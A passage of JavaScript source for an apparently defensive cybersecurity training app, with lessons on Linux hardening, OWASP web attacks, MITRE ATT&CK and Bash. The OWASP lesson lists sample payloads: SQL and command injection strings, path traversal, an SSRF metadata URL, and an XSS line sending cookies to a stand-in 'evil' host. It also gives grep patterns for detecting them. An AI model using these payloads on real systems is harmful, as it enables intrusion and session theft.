inbound, then allow only the ports you need, from the sources you need. Add SSH before you enable the firewall, or you will cut yourself off.", "idea": "Default deny, allow specific, log drops, review rules regularly.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["ufw basics", "Simple firewall front end for Ubuntu.", "sudo ufw default deny incoming   sudo ufw default allow outgoing", "Sets the safe default."], ["Allow services", "Open only what is needed.", "sudo ufw allow 22/tcp   sudo ufw allow 443/tcp", "Do SSH first."], ["Limit SSH", "Rate limits repeated connections.", "sudo ufw limit 22/tcp", "Mild brute force protection."], ["Enable and check", "Turn on and view rules.", "sudo ufw enable   sudo ufw status verbose", "Always confirm the status."], ["firewalld", "Zones and services on RHEL family.", "sudo firewall-cmd --add-service=https --permanent   sudo firewall-cmd --reload", "--permanent saves, reload applies."], ["nftables and iptables", "Lower level packet filters.", "sudo nft list ruleset   sudo iptables -L -n -v", "Know how to read them."], ["Egress", "Control outbound traffic too.", "Allow only needed destinations on servers", "Limits malware calling home."]]}, {"label": "Accounts and sudo", "tag": "IDENTITY", "title": "Accounts, passwords and sudo", "text": "Remove or lock accounts that are not needed, give every person their own account, and use sudo with narrow rules instead of sharing root. Strong password rules and account lockout matter for local logins. Check regularly for accounts with empty passwords or extra UID 0.", "idea": "One person, one account. Admin rights through sudo. Only root has UID 0.", "scene": {"k": 4}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Extra UID 0", "Any account with UID 0 is as powerful as root.", "awk -F: '$3==0' /etc/passwd", "Only root should be listed."], ["Empty passwords", "Accounts that need no password.", "sudo awk -F: '$2==\"\"' /etc/shadow", "Fix at once."], ["Lock unused accounts", "Disable login without deleting.", "sudo passwd -l olduser   sudo usermod -s /usr/sbin/nologin olduser", "Keeps files, blocks access."], ["sudo rules", "Give just the command needed.", "sudo visudo -f /etc/sudoers.d/deploy   deploy ALL=(root) /usr/bin/systemctl restart app", "visudo checks syntax. Avoid ALL=(ALL) ALL for services."], ["Password aging", "Expiry rules per account.", "sudo chage -l user   sudo chage -M 90 user", "Forces periodic change where policy needs it."], ["Password quality", "PAM modules enforce rules.", "/etc/security/pwquality.conf   minlen = 14", "Reject weak passwords."], ["Review logins", "Who has been on the system.", "last -n 10   lastb | head   who", "Spot unknown logins."]]}, {"label": "Filesystem", "tag": "FILES", "title": "Permissions, mount options and SUID", "text": "Limit what can be written and executed. Separate partitions with restrictive mount options stop some attacks, and unexpected SUID files or world-writable files are a common privilege escalation path. Combine this with the permissions lesson.", "idea": "noexec, nosuid and nodev on temporary and data partitions. Find odd SUID and world-writable files.", "scene": {"k": 5}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Mount options", "noexec blocks running programs, nosuid ignores SUID bits, nodev ignores device files.", "tmpfs /tmp tmpfs defaults,noexec,nosuid,nodev 0 0", "Stops dropped payloads running from /tmp."], ["Find SUID files", "Programs that run as their owner.", "sudo find / -xdev -perm -4000 -type f 2>/dev/null", "Compare with a known list. Unexpected ones are red flags."], ["World-writable files", "Anyone can change them.", "sudo find / -xdev -type f -perm -0002 2>/dev/null", "Tighten with chmod o-w."], ["Files without owner", "Left over from deleted users.", "sudo find / -xdev -nouser -o -nogroup 2>/dev/null", "Assign or remove them."], ["umask", "Default permissions for new files.", "umask 027", "027 keeps new files private from others."], ["Sensitive files", "Keep secrets restricted.", "chmod 600 ~/.ssh/id_ed25519   chmod 640 /etc/shadow", "Correct permissions on /etc/shadow, SSH keys, tokens."], ["Sticky bit", "Only the owner can delete in shared folders.", "chmod +t /shared   ls -ld /tmp", "/tmp already has it."]]}, {"label": "Auditing", "tag": "DETECTION", "title": "Logging, auditd and file integrity", "text": "Hardening is not finished until you can see what happens. Keep logs, send them to another host, record security-relevant events with auditd and detect changes to important files with an integrity tool such as AIDE. Attackers often try to erase local logs, so a remote copy matters.", "idea": "Log, forward, audit, and compare file hashes with a known baseline.", "scene": {"k": 6}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Logs to keep", "Authentication and system events.", "/var/log/auth.log (Debian) or /var/log/secure (RHEL)   journalctl -u ssh", "Basis of every investigation."], ["Remote logging", "Forward logs to a central server.", "rsyslog: *.* @@loghost:514", "Attackers cannot erase what already left."], ["auditd rules", "Record file and command events.", "sudo auditctl -w /etc/passwd -p wa -k passwd_changes", "Watches writes and attribute changes with a key."], ["Search audit logs", "Query by key.", "sudo ausearch -k passwd_changes --start today", "Answers who changed what."], ["AIDE", "Compares files with saved hashes.", "sudo aideinit   sudo aide --check", "Detects tampered binaries and configs."], ["Retention", "Keep enough history.", "/etc/logrotate.conf   journald SystemMaxUse", "Short retention hides slow attacks."], ["Time sync", "Correct clocks make logs comparable.", "timedatectl status   chronyc tracking", "Without it, timelines do not match."]]}, {"label": "Kernel and MAC", "tag": "DEEP", "title": "sysctl, SELinux, AppArmor and a checklist", "text": "Kernel settings (sysctl) harden networking and memory behaviour. Mandatory access control (SELinux on RHEL, AppArmor on Ubuntu) confines each service even if it is compromised. Keep MAC in enforcing mode and learn to read denials rather than turning it off.", "idea": "Do not run setenforce 0 as a fix. Read the denial, then allow the specific access.", "scene": {"k": 7}, "cols": ["Means", "Example", "Why it matters"], "rows": [["sysctl network settings", "Safer defaults.", "net.ipv4.conf.all.rp_filter=1   net.ipv4.tcp_syncookies=1   net.ipv4.conf.all.accept_redirects=0", "Put in /etc/sysctl.d/99-hardening.conf and apply with sudo sysctl --system."], ["Kernel pointers", "Hide addresses from normal users.", "kernel.kptr_restrict=2   kernel.dmesg_restrict=1", "Makes exploit writing harder."], ["SELinux", "Labels and policy confine processes.", "getenforce   sudo ausearch -m avc -ts recent", "Enforcing mode is the goal."], ["AppArmor", "Per-program profiles.", "sudo aa-status", "Keep profiles in enforce mode."], ["Compliance scans", "Check against a benchmark.", "sudo oscap xccdf eval --profile ... ssg-ubuntu.xml   sudo lynis audit system", "Re-run after changes and record the score."], ["Final checklist", "Quick review.", "Patched, only needed ports, SSH keys only, firewall on, sudo narrow, logs forwarded, backups tested", "Repeat on a schedule."], ["Backups", "Hardening does not replace recovery.", "Offline copy and a tested restore", "Needed for ransomware and mistakes."]]}]
});

/* ---------- Web attacks and OWASP lesson ---------- */
var OWSM=[[["Level", "Intermediate"], ["List", "OWASP Top 10"], ["Edition", "2025"], ["Log", "access.log"]], [["Level", "Intermediate"], ["Log hint", "' OR 1=1"], ["Fix", "prepared statements"], ["Tool", "sqlmap (attackers)"]], [["Level", "Intermediate"], ["Cookie", "HttpOnly Secure"], ["Header", "Content-Security-Policy"], ["Token", "CSRF token"]], [["Level", "Advanced"], ["Log hint", "../ and %2e%2e"], ["Cloud", "IMDSv2"], ["Fix", "server-side checks"]], [["Level", "Intermediate"], ["Status", "401 / 403"], ["Defence", "MFA"], ["Alert", "failed logins"]], [["Level", "Advanced"], ["File", "/var/log/nginx/access.log"], ["Tools", "grep awk sort uniq"], ["Check", "X-Forwarded-For"]]];
var OWSN=[[["Browser", "sends requests", "server", "run"], ["WAF / proxy", "filters", "shield", "ok"], ["App", "logic", "gear", "ok"], ["Database", "data", "disk", "ok"], ["Logs", "access, error", "file", "ok"], ["OWASP Top 10", "risk list", "key", "ok"]], [["quote '", "breaks the query", "key", "bad"], ["UNION SELECT", "steals data", "disk", "bad"], ["; | &&", "shell separators", "gear", "bad"], ["prepared stmt", "safe", "shield", "ok"], ["least priv DB", "limits damage", "lock", "ok"], ["WAF", "extra filter", "shield", "ok"]], [["reflected XSS", "in the link", "file", "bad"], ["stored XSS", "saved in page", "disk", "bad"], ["CSRF", "forged request", "key", "bad"], ["HttpOnly", "hides cookie", "lock", "ok"], ["SameSite", "limits sending", "shield", "ok"], ["CSP", "script allow-list", "gear", "ok"]], [["IDOR", "change the ID", "key", "bad"], ["traversal", "../../etc/passwd", "file", "bad"], ["SSRF", "server fetches URL", "cloud", "bad"], ["IMDS", "cloud keys", "server", "bad"], ["deny default", "server checks", "shield", "ok"], ["IMDSv2", "cloud protection", "lock", "ok"]], [["brute force", "many guesses", "key", "bad"], ["stuffing", "leaked pairs", "file", "bad"], ["spraying", "one password, many users", "server", "bad"], ["MFA", "second factor", "lock", "ok"], ["rate limit", "slow down", "clock", "ok"], ["lockout", "after failures", "shield", "ok"]], [["top IPs", "who is loud", "server", "run"], ["status codes", "401 404 500", "gear", "ok"], ["odd URLs", "admin, .env, ../", "file", "bad"], ["user agents", "scanners", "key", "bad"], ["timeline", "when", "clock", "ok"], ["block", "WAF or firewall", "shield", "ok"]]];
var OWSC=["Input in, trust nothing", "Parameterise, never concatenate", "Encode output, protect cookies", "Check on the server, deny by default", "MFA stops most password attacks", "Count by IP, URL and status"];
function OWSMetrics(s){return OWSM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawOWS(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=OWSN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,OWSC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'owasp',icon:'shield',parts:[["server", {}, "Web app", "Takes input and acts on it."], ["shield", {}, "WAF", "Filters known-bad requests."], ["file", {"t": "doc"}, "Log", "Access log lines are your evidence."], ["key", {}, "Session", "Cookie that proves who the user is."]],name:'Web attacks and OWASP',
  blurb:"The common web attacks from the OWASP Top 10: injection, XSS, CSRF, access control flaws, SSRF and login attacks, and how to spot them in logs.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "attack"]],
  draw:drawOWS,metrics:OWSMetrics,
  steps:[{"label": "Overview", "tag": "WEB", "title": "How web attacks work", "text": "Web apps take input from strangers and act on it. Most attacks happen when the app trusts that input too much. The OWASP Top 10 (2025 edition, the current one; check owasp.org for updates) ranks the most common risk categories. As an analyst you meet them as strange requests in web logs and WAF alerts.", "idea": "Never trust input, check permissions on the server, and log what matters.", "scene": {"k": 0}, "cols": ["Means", "Example", "Defence / detection"], "rows": [["A01 Broken access control", "Users do things they should not be allowed to. SSRF is now part of this group.", "Changing /invoice/101 to /invoice/102", "Check permission on every request on the server."], ["A02 Security misconfiguration", "Unsafe defaults and exposed features.", "Debug mode on, directory listing, default admin", "Hardened configs and scanning."], ["A03 Software supply chain failures", "Trusting broken or poisoned dependencies, build tools and update channels.", "Malicious package, hijacked build step, unpatched library", "Inventory (SBOM), pin and verify dependencies, protect the pipeline."], ["A04 Cryptographic failures", "Weak or missing encryption of data.", "HTTP login, old hashes, exposed backups", "HTTPS everywhere, strong password hashing."], ["A05 Injection", "Input is run as a command or query.", "SQL injection, command injection, XSS", "Parameterised queries and output encoding."], ["A06 Insecure design", "Flaws in the design, not the code.", "No limit on password attempts", "Threat model early."], ["A07 Authentication failures", "Weak login and session handling.", "No lockout, predictable sessions", "MFA, lockout, secure cookies."], ["A08 Software or data integrity failures", "Trusting unverified code or data.", "Unsigned updates, insecure deserialisation", "Verify signatures in pipelines."], ["A09 Logging and alerting failures", "Logs exist but nobody is alerted, or logs are missing.", "No login failure logs, no alert on them", "Log and alert on security events."], ["A10 Mishandling of exceptional conditions", "App fails open or leaks details when something unexpected happens.", "Stack trace shown to users, error skips the permission check", "Fail closed, handle every error path, test odd inputs."]]}, {"label": "Injection", "tag": "A05", "title": "SQL injection and command injection", "text": "In SQL injection, user input changes the meaning of a database query. In command injection it changes a shell command. Both come from building commands by joining strings. In logs you see odd characters such as quotes, comment markers and shell separators in parameters.", "idea": "Use parameterised queries and never pass input to a shell.", "scene": {"k": 1}, "cols": ["Means", "Example", "Defence / detection"], "rows": [["SQL injection", "Input becomes part of the SQL.", "id=1' OR '1'='1", "Parameterised queries. Database account with minimum rights."], ["Union and error based", "Attacker reads data through the response.", "id=1 UNION SELECT user,pass FROM users", "Look for UNION, SELECT, information_schema in logs."], ["Blind and time based", "No visible output, attacker measures delay.", "id=1; SELECT SLEEP(5)", "Look for repeated similar requests and slow responses."], ["Command injection", "Input reaches a shell.", "host=8.8.8.8; cat /etc/passwd", "Avoid shells, validate against allow-lists."], ["Log hunting", "Search for tell-tale strings (URL encoded too).", "grep -Ei \"union|select|sleep\\(|%27|--\" access.log", "Count by source IP."], ["Scanner signs", "Tools announce themselves.", "User-Agent: sqlmap, nikto, nmap", "Block and alert."], ["Impact", "Data theft, login bypass, remote code execution.", "Dump of the users table", "Contain, rotate credentials, review the database."]]}, {"label": "XSS and CSRF", "tag": "BROWSER", "title": "XSS, CSRF and cookies", "text": "Cross-site scripting (XSS) makes a victim browser run attacker script from a trusted site, often to steal a session cookie. CSRF tricks a logged-in browser into sending an unwanted request. Cookie flags and output encoding are the main defences.", "idea": "Encode output, set HttpOnly, Secure and SameSite on cookies, use CSRF tokens and a Content Security Policy.", "scene": {"k": 2}, "cols": ["Means", "Example", "Defence / detection"], "rows": [["Reflected XSS", "Script in a link is echoed back to the victim.", "?q=<script>alert(1)<\/script>", "Encode output, validate input."], ["Stored XSS", "Script saved in a comment or profile and shown to others.", "A comment containing <script> or onerror=", "Sanitise on input and output."], ["Session theft", "Script reads document.cookie.", "new Image().src=\"//evil/?\"+document.cookie", "HttpOnly cookies cannot be read by script."], ["CSRF", "A logged-in browser is made to send a change request.", "Hidden form posting /transfer", "CSRF tokens and SameSite cookies."], ["Security headers", "Tell the browser to be stricter.", "Content-Security-Policy, X-Content-Type-Options: nosniff, Strict-Transport-Security", "Check with curl -I and online scanners."], ["Detect in logs", "Encoded script tags in parameters.", "%3Cscript%3E   onerror=", "Alert on these patterns."]]}, {"label": "Access control", "tag": "A01", "title": "Broken access control, IDOR and SSRF", "text": "Authentication is who you are; access control is what you may do. IDOR (insecure direct object reference) is changing an identifier to read someone else's data. Path traversal reads files outside the web folder. SSRF makes the server call internal addresses, including the cloud metadata service.", "idea": "Check permission on the server for every object and action. Deny by default.", "scene": {"k": 3}, "cols": ["Means", "Example", "Defence / detection"], "rows": [["IDOR", "Predictable IDs let users view others' records.", "/api/orders/1001 then /api/orders/1002", "Verify the record belongs to the user."], ["Path traversal", "Escape the intended folder.", "?file=../../../etc/passwd", "Do not build paths from input. Canonicalise and check."], ["Forced browsing", "Guessing hidden URLs.", "/admin, /backup.zip, /.git/", "Many 404s from one IP is scanning."], ["SSRF", "Server requests an attacker-chosen URL.", "url=http://169.254.169.254/latest/meta-data/", "Block internal ranges, use IMDSv2 on AWS."], ["Privilege escalation in apps", "A normal user reaches admin functions.", "Changing role=user to role=admin", "Never trust client-side fields."], ["Log hunting", "Look for sequential IDs and traversal strings.", "grep -E \"\\.\\./|%2e%2e|169\\.254\" access.log", "Many different IDs from one session is suspicious."]]}, {"label": "Auth and sessions", "tag": "A07", "title": "Login attacks and session security", "text": "Attackers guess passwords (brute force), try leaked passwords across sites (credential stuffing) or spray one common password across many accounts. Good defences are multi-factor authentication, rate limits, lockout and monitoring for patterns across accounts.", "idea": "One source with many failures is brute force. Many sources with one try each can be stuffing or spraying.", "scene": {"k": 4}, "cols": ["Means", "Example", "Defence / detection"], "rows": [["Brute force", "Many passwords against one account.", "Hundreds of POST /login for admin", "Lockout, rate limit, alert."], ["Credential stuffing", "Leaked username and password pairs from other breaches.", "Many accounts, each tried once or twice", "MFA, breached password checks."], ["Password spraying", "One common password across many accounts.", "Summer2026! for every user", "Alert on failures across accounts."], ["Session handling", "Tokens must be random, expire and be renewed after login.", "Set-Cookie: sid=...; HttpOnly; Secure; SameSite=Lax", "Rotate on login, invalidate on logout."], ["Password storage", "Slow salted hashes.", "bcrypt, scrypt, Argon2", "Never MD5 or plain SHA for passwords."], ["Log hunting", "Count failures by IP and by user.", "awk '$9==401{print $1}' access.log | sort | uniq -c | sort -nr | head", "Top IPs first."]]}, {"label": "Reading web logs", "tag": "ANALYSIS", "title": "Spotting attacks in access logs", "text": "A web access log line shows source IP, time, request, status and size. Counting by IP, URL and status code finds most attacks quickly. Remember the IP may be a proxy, so check X-Forwarded-For.", "idea": "Count, then read the interesting lines. Keep the raw log as evidence.", "scene": {"k": 5}, "cols": ["Looks like", "Meaning", "Next step"], "rows": [["Log line anatomy", "IP, time, request, status, bytes, referrer, agent.", "203.0.113.7 - - [10/Nov/2026:10:01:02] \"GET /login HTTP/1.1\" 200 512 \"-\" \"curl/8.0\"", "Know each field before filtering."], ["Top source IPs", "Who sends the most requests.", "awk '{print $1}' access.log | sort | uniq -c | sort -nr | head", "A very high count from one IP may be a scan."], ["Status distribution", "Count by status.", "awk '{print $9}' access.log | sort | uniq -c", "Spike of 404 = scanning, 401 = guessing, 500 = something broke."], ["Sensitive paths", "Requests for files that should not exist.", "grep -E \"\\.env|\\.git|wp-login|phpmyadmin\" access.log", "Probing for mistakes."], ["Scanner agents", "Tool names in the User-Agent.", "grep -Ei \"sqlmap|nikto|nmap|masscan\" access.log", "Known scanners. Block and note."], ["What happened next", "Did the attacker succeed?", "Look for 200 responses and large sizes after probes", "A 200 after many failures needs a closer look."]]}]
});

/* ---------- MITRE ATT&CK lesson ---------- */
var ATKM=[[["Level", "Intermediate"], ["Matrix", "Enterprise"], ["ID", "T1053.003"], ["Site", "attack.mitre.org"]], [["Level", "Intermediate"], ["Count", "15 tactics"], ["First", "TA0043"], ["Last", "TA0040"]], [["Level", "Advanced"], ["Logs", "auth.log, audit"], ["Files", "cron, systemd, ssh"], ["Tool", "grep, find, ausearch"]], [["Level", "Advanced"], ["Output", "timeline"], ["Goal", "coverage"], ["Use", "reports, hunts"]]];
var ATKN=[[["Tactics", "the goal", "key", "run"], ["Techniques", "the method", "gear", "ok"], ["Sub-techniques", "details", "file", "ok"], ["Groups", "who uses them", "server", "ok"], ["Mitigations", "defences", "shield", "ok"], ["Detections", "data sources", "cloud", "ok"]], [["Recon / Resource", "prepare", "cloud", "run"], ["Initial Access", "get in", "key", "ok"], ["Execution / Persistence", "run, stay", "gear", "ok"], ["Priv Esc / Defence Evasion", "rise, hide", "shield", "ok"], ["Cred / Discovery / Lateral", "look, move", "server", "ok"], ["Collection / C2 / Exfil / Impact", "take, damage", "disk", "bad"]], [["T1110", "brute force", "key", "bad"], ["T1078", "valid accounts", "lock", "bad"], ["T1053.003", "cron persistence", "clock", "bad"], ["T1543.002", "systemd service", "gear", "bad"], ["T1098.004", "SSH keys", "key", "bad"], ["T1070", "log clearing", "file", "bad"]], [["T1110", "guessing", "key", "bad"], ["T1078", "login worked", "lock", "bad"], ["T1053.003", "cron added", "clock", "bad"], ["T1071", "beaconing", "cloud", "bad"], ["timeline", "order of events", "file", "ok"], ["gap", "what you missed", "shield", "ok"]]];
var ATKC=["Tactic, technique, sub-technique", "Fourteen goals from recon to impact", "Technique, artefact, command", "Map events, find the first gap"];
function ATKMetrics(s){return ATKM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawATK(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=ATKN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,ATKC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'attack',icon:'shield',parts:[["shield", {}, "Tactic", "The goal of the attacker."], ["gear", {}, "Technique", "How the goal is reached."], ["file", {"t": "doc"}, "Evidence", "The log or file artefact left behind."], ["key", {}, "Detection", "A rule or hunt that finds it."]],name:'MITRE ATT&CK',
  blurb:"Understand the ATT&CK framework: tactics, techniques, Linux examples you can detect and how to map an incident to a timeline.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "attacker action"]],
  draw:drawATK,metrics:ATKMetrics,
  steps:[{"label": "What it is", "tag": "FRAMEWORK", "title": "MITRE ATT&CK in plain words", "text": "ATT&CK is a public catalogue of how real attackers behave. It is organised as tactics (the goal, the why), techniques (the method, the how) and sub-techniques. Analysts use it as a shared language: tag an alert with a technique ID, find detection gaps and plan hunts. IDs here follow the Enterprise matrix (v19, April 2026); check attack.mitre.org for the current version.", "idea": "Tactic = goal. Technique = how. Example: Persistence (TA0003) by cron job (T1053.003).", "scene": {"k": 0}, "cols": ["Means", "Example", "Where to look"], "rows": [["Tactic", "The attacker's goal at that stage.", "Initial Access, Persistence, Exfiltration", "Group alerts by goal to see the story."], ["Technique", "How the goal is reached.", "T1110 Brute Force", "Map each alert or log to one."], ["Sub-technique", "A specific variant.", "T1110.003 Password Spraying", "Gives precise detection ideas."], ["Procedure", "How a real group did it.", "A named group uses a specific tool", "Appears in each technique page."], ["Navigator", "Colour a matrix with what you detect.", "ATT&CK Navigator layer", "Shows coverage and gaps."], ["Not a kill chain", "Steps need not happen in order.", "Persistence may come after Discovery", "Use it as a map, not a checklist."]]}, {"label": "Tactics", "tag": "15 GOALS", "title": "The tactics in order", "text": "The Enterprise matrix has fifteen tactics. Since v19 (April 2026) the old Defence Evasion tactic is split into Stealth and Defence Impairment. They roughly follow an attack from planning to impact. Learn the names and IDs, then attach examples from systems you know.", "idea": "Reconnaissance to Impact: plan, get in, stay, move, take, damage.", "scene": {"k": 1}, "cols": ["ID", "What the attacker wants", "Linux example"], "rows": [["TA0043 Reconnaissance", "Gather information.", "Scanning, searching public data", "Firewall and flow logs"], ["TA0042 Resource Development", "Prepare infrastructure.", "Buy domains, rent servers", "Mostly outside your logs"], ["TA0001 Initial Access", "Get in.", "Exposed service, stolen password, phishing", "Web, VPN, SSH logs"], ["TA0002 Execution", "Run code.", "Shell commands, scripts", "auditd, shell history"], ["TA0003 Persistence", "Stay after reboot.", "Cron, systemd service, SSH key", "Crontabs, unit files, authorized_keys"], ["TA0004 Privilege Escalation", "Gain higher rights.", "SUID file, sudo misuse", "auth.log, find SUID"], ["TA0005 Stealth", "Stay hidden and blend in.", "Hide files, timestomping, masquerading", "Odd timestamps, unexpected file names"], ["TA0112 Defence Impairment", "Switch off or blind the defences.", "Clear logs, stop security services", "Missing or empty logs, stopped agents"], ["TA0006 Credential Access", "Steal passwords or keys.", "Brute force, reading /etc/shadow", "Failed logins, file access"], ["TA0007 Discovery", "Learn the environment.", "whoami, ss, ls, ps", "Command history"], ["TA0008 Lateral Movement", "Move to other hosts.", "SSH with stolen keys", "Auth logs on other hosts"], ["TA0009 Collection", "Gather data.", "Archive files with tar", "Unusual archives"], ["TA0011 Command and Control", "Talk to the attacker.", "Beaconing, DNS tunnelling", "Flow and DNS logs"], ["TA0010 Exfiltration", "Take the data out.", "Large uploads", "Flow logs, proxy logs"], ["TA0040 Impact", "Damage or disrupt.", "Ransomware, crypto mining", "CPU, file changes"]]}, {"label": "Linux techniques", "tag": "MAPPED", "title": "Linux techniques you can detect", "text": "These are common techniques on Linux servers. Each one maps to something you already learned in the logs, accounts, permissions and hardening lessons.", "idea": "For each technique know the artefact it leaves and the command that shows it.", "scene": {"k": 2}, "cols": ["Technique", "What it looks like", "Detect"], "rows": [["T1110 Brute Force", "Many failed SSH logins.", "grep \"Failed password\" /var/log/auth.log | wc -l", "Count by source IP."], ["T1078 Valid Accounts", "Login from an unusual place or time.", "last -a | head   lastlog", "Compare with normal pattern."], ["T1190 Exploit Public App", "Odd requests then a shell from the web user.", "Web log probes, then www-data running sh", "Process list and web logs."], ["T1053.003 Cron", "New scheduled job.", "crontab -l   ls -l /etc/cron.d /var/spool/cron", "Look for new files and odd commands."], ["T1543.002 Systemd service", "Unknown service running a script.", "systemctl list-unit-files --state=enabled", "Check unit files and timestamps."], ["T1098.004 SSH authorized keys", "Extra public key added.", "cat ~/.ssh/authorized_keys   ls -l ~/.ssh", "Unknown keys mean persistence."], ["T1136.001 Create account", "New local user.", "grep useradd /var/log/auth.log   tail /etc/passwd", "Compare with change records."], ["T1548.001 SUID abuse", "New SUID binary.", "find / -xdev -perm -4000 -type f", "Compare with a baseline list."], ["T1070.002 Clear logs", "Truncated or deleted logs.", "ls -l /var/log   journalctl --verify", "A gap in time or empty file is a clue. ATT&CK v19 lists T1070 under Stealth."], ["T1070.003 Clear history", "History cleared.", "ls -l ~/.bash_history", "Zero size or missing is suspicious."], ["T1021.004 SSH lateral movement", "One host logging into many others.", "Auth logs across hosts", "Centralised logs help."], ["T1071.004 DNS C2", "Tunnelling over DNS.", "Long random subdomains", "DNS logs."], ["T1048 Exfil over other protocol", "Large unusual outbound transfer.", "ss -tan   flow logs", "Compare with a baseline."], ["T1496 Resource hijacking", "Crypto miner using CPU.", "top   ps aux --sort=-%cpu | head", "Unknown high-CPU process."]]}, {"label": "Using ATT&CK", "tag": "PRACTICE", "title": "Mapping an incident and building detections", "text": "Walk through an example: failed logins from one IP (T1110), then a success (T1078), a new cron job (T1053.003) and an outbound connection every minute (T1071). Tag each event, write the timeline and decide which detection would have fired first. Gaps show where to add logging.", "idea": "Map, find the first detectable step, and fix the earliest gap.", "scene": {"k": 3}, "cols": ["Means", "Example", "Where to look"], "rows": [["Step 1: collect", "Gather the events with timestamps.", "auth.log, crontab, flow logs", "Sort by time."], ["Step 2: tag", "Give each event a technique.", "Failed logins = T1110", "Use one ID per event."], ["Step 3: timeline", "Order and group by tactic.", "Credential Access to Initial Access to Persistence to C2", "Shows the attack path."], ["Step 4: gaps", "Which step did you not see?", "No process logging", "Add auditd or EDR data."], ["Step 5: detections", "Write rules for early steps.", "Alert: 10 failed SSH then success from same IP", "Earlier detection means less damage."], ["Reporting", "Use IDs in tickets and reports.", "\"Observed T1053.003 on web01\"", "Gives everyone the same words."], ["Related frameworks", "Other models you will meet.", "Cyber Kill Chain, Diamond Model, NIST CSF", "ATT&CK is the most detailed for behaviours."]]}]
});

/* ---------- Bash scripting lesson ---------- */
var BSHM=[[["Level", "Beginner"], ["Shell", "bash"], ["Run", "./hello.sh"], ["Check", "echo $?"]], [["Level", "Beginner"], ["Assign", "a=5 (no spaces)"], ["Args", "$1 $@ $#"], ["Capture", "$(date)"]], [["Level", "Beginner"], ["Syntax", "[[ ... ]]"], ["Files", "-f -d -r -x"], ["Numbers", "-eq -lt"]], [["Level", "Intermediate"], ["for", "for x in ...; do"], ["lines", "while read -r"], ["numbers", "seq 1 5"]], [["Level", "Intermediate"], ["Define", "name() { ...; }"], ["Flags", "getopts"], ["Scope", "local"]], [["Level", "Intermediate"], ["Count", "sort | uniq -c"], ["Fields", "awk '{print $1}'"], ["Edit", "sed"]], [["Level", "Advanced"], ["Strict", "set -euo pipefail"], ["Lint", "shellcheck"], ["Temp", "mktemp"]], [["Level", "Advanced"], ["Test", "sample data first"], ["Run", "cron or timer"], ["Lint", "shellcheck"]]];
var BSHN=[[["#!/bin/bash", "shebang", "file", "run"], ["chmod +x", "make runnable", "key", "ok"], ["./script.sh", "run it", "gear", "ok"], ["$?", "exit status", "clock", "ok"], ["echo", "print text", "server", "ok"], ["comments", "# notes", "file", "ok"]], [["name=value", "assign", "file", "run"], ["\"$name\"", "read, quoted", "key", "ok"], ["$1 $2", "arguments", "gear", "ok"], ["$#", "count", "clock", "ok"], ["$(cmd)", "command output", "server", "ok"], ["${var:-x}", "default", "shield", "ok"]], [["if [[ ]]", "test", "gear", "run"], ["-f -d -r", "file tests", "file", "ok"], ["-eq -gt", "numbers", "clock", "ok"], ["== !=", "strings", "key", "ok"], ["&& ||", "combine", "server", "ok"], ["exit 1", "fail", "shield", "bad"]], [["for x in", "list", "gear", "run"], ["for f in *.log", "glob", "file", "ok"], ["while read", "lines", "server", "ok"], ["seq", "numbers", "clock", "ok"], ["break/continue", "control", "key", "ok"], ["done", "close loop", "shield", "ok"]], [["func()", "reusable", "gear", "run"], ["local", "scoped variable", "key", "ok"], ["return", "status code", "clock", "ok"], ["getopts", "flags", "file", "ok"], ["usage()", "help text", "server", "ok"], ["main", "entry point", "shield", "ok"]], [["grep", "filter lines", "file", "run"], ["awk", "pick fields", "gear", "ok"], ["sort", "order", "clock", "ok"], ["uniq -c", "count", "server", "ok"], ["sed", "edit text", "key", "ok"], ["cut", "columns", "file", "ok"]], [["set -e", "stop on error", "shield", "run"], ["set -u", "undefined = error", "key", "ok"], ["pipefail", "pipe errors count", "gear", "ok"], ["trap", "cleanup", "clock", "ok"], ["mktemp", "safe temp", "file", "ok"], ["shellcheck", "lint", "server", "ok"]], [["disk check", "df -h", "disk", "run"], ["failed logins", "grep + awk", "key", "ok"], ["port report", "ss", "server", "ok"], ["backup", "tar + date", "file", "ok"], ["hash check", "sha256sum", "shield", "ok"], ["cron", "schedule", "clock", "ok"]]];
var BSHC=["Shebang, chmod +x, ./run", "Quote every variable", "Test, then act or exit 1", "for over lists, while read over lines", "Functions plus getopts", "grep, awk, sort, uniq -c", "Strict mode, trap, ShellCheck", "Small scripts that save time"];
function BSHMetrics(s){return BSHM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawBSH(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=BSHN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,BSHC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'bash',icon:'server',parts:[["file", {"t": "doc"}, "Script", "A text file of commands starting with a shebang."], ["gear", {}, "Shell", "Runs each command and tracks its exit status."], ["server", {}, "Output", "stdout for results, stderr for errors."], ["shield", {}, "Safety", "Strict mode, quoting and ShellCheck."]],name:'Bash scripting',
  blurb:"Write safe, useful Bash scripts: variables, conditions, loops, functions, text processing, strict mode and real admin and analyst examples.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
